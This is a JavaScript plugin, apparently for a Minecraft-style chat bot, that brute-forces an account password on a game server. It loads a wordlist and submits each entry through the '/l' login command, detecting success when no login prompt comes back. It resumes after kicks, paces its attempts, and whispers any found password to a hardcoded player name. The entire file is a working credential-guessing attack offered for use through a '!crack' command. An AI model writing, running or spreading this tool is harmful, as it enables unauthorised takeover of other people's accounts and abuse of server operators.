// plugins/password-cracker/index.js
const fs = require('fs');
const path = require('path');

module.exports = ({ bot, commands, config, crackingRef }) => {
  const pluginConfig = config.passwordCracker || {};

  const passwordFile = pluginConfig.passwordFile || path.join(__dirname, 'passwords.txt');
  const progressFile = pluginConfig.progressFile || path.join(__dirname, 'crack_progress.txt');
  const loginCommand = pluginConfig.loginCommand || '/l %s';
  const loginNeededKeywords = pluginConfig.loginNeededKeywords || ['[KazeDL]', '请先登录'];
  const attemptDelay = pluginConfig.attemptDelay || 1500;
  const loginCheckDelay = pluginConfig.loginCheckDelay || 2000;
  const usePublicChatTest = pluginConfig.usePublicChatTest !== false; // 默认 true
  const publicTestMessage = pluginConfig.publicTestMessage || '1';

  let attempting = false;
  let stopRequested = false;
  let passwords = [];
  let currentIndex = 0;

  const setCracking = (val) => { attempting = val; crackingRef(val); };

  function loadPasswords() {
    try {
      const data = fs.readFileSync(passwordFile, 'utf8');
      passwords = data.split(/\r?\n/).filter(line => line.trim() !== '');
      console.log(`[Crack] 已加载 ${passwords.length} 个密码`);
    } catch (err) {
      console.error('[Crack] 读取密码文件失败:', err.message);
    }
  }

  function saveProgress(index) {
    try {
      fs.writeFileSync(progressFile, index.toString(), 'utf8');
    } catch (err) {}
  }

  function loadProgress() {
    try {
      if (fs.existsSync(progressFile)) {
        return parseInt(fs.readFileSync(progressFile, 'utf8'), 10) || 0;
      }
    } catch (err) {}
    return 0;
  }

  function clearProgress() {
    try { if (fs.existsSync(progressFile)) fs.unlinkSync(progressFile); } catch (err) {}
  }

  async function tryPassword(password) {
    console.log(`[Crack] 尝试密码: ${password}`);
    bot.chat(loginCommand.replace('%s', password));
    await new Promise(resolve => setTimeout(resolve, loginCheckDelay));

    if (usePublicChatTest) {
      bot.chat(publicTestMessage);
    } else {
      // 备用方案：使用测试命令（如果有）
      const testCommand = pluginConfig.testCommand || '/home';
      bot.chat(testCommand);
    }

    return new Promise((resolve) => {
      const timeout = setTimeout(() => {
        bot.removeListener('message', listener);
        console.log('[Crack] 登录成功！');
        resolve(true);
      }, 3000);

      const listener = (message) => {
        const text = message.toString().toLowerCase();
        if (loginNeededKeywords.some(kw => text.includes(kw.toLowerCase()))) {
          clearTimeout(timeout);
          bot.removeListener('message', listener);
          resolve(false);
        }
      };
      bot.on('message', listener);
    });
  }

  async function startCracking() {
    if (attempting) return;
    loadPasswords();
    if (passwords.length === 0) return;

    currentIndex = loadProgress();
    if (currentIndex >= passwords.length) currentIndex = 0;

    setCracking(true);
    stopRequested = false;
    console.log(`[Crack] 开始，从第 ${currentIndex+1}/${passwords.length} 个`);

    for (let i = currentIndex; i < passwords.length && !stopRequested; i++) {
      const password = passwords[i].trim();
      if (!password) continue;

      saveProgress(i);
      const success = await tryPassword(password);
      if (success) {
        console.log(`[Crack] 成功！密码: ${password}`);
        bot.whisper('Albert__Enstein', `> 密码已找到: ${password}`);
        clearProgress();
        stopRequested = true;
        setCracking(false);
        return;
      } else {
        console.log(`[Crack] 失败: ${password}`);
      }

      if (i < passwords.length - 1 && !stopRequested) {
        await new Promise(resolve => setTimeout(resolve, attemptDelay));
      }
    }

    console.log('[Crack] 所有密码尝试完毕');
    clearProgress();
    setCracking(false);
  }

  bot.on('kicked', () => {
    if (attempting) saveProgress(currentIndex);
  });

  commands.register({
    name: 'crack',
    description: '开始/停止密码尝试',
    execute: (username, args) => {
      const action = args[0] ? args[0].toLowerCase() : 'start';
      if (action === 'start') {
        if (attempting) {
          bot.whisper(username, '> 已在尝试中');
          return;
        }
        startCracking();
        bot.whisper(username, `> 开始尝试密码，间隔 ${attemptDelay/1000}秒`);
      } else if (action === 'stop') {
        stopRequested = true;
        setCracking(false);
        bot.whisper(username, '> 已停止');
      } else {
        bot.whisper(username, '> 用法: !crack [start|stop]');
      }
    }
  });

  bot.on('end', () => {
    setCracking(false);
  });
};
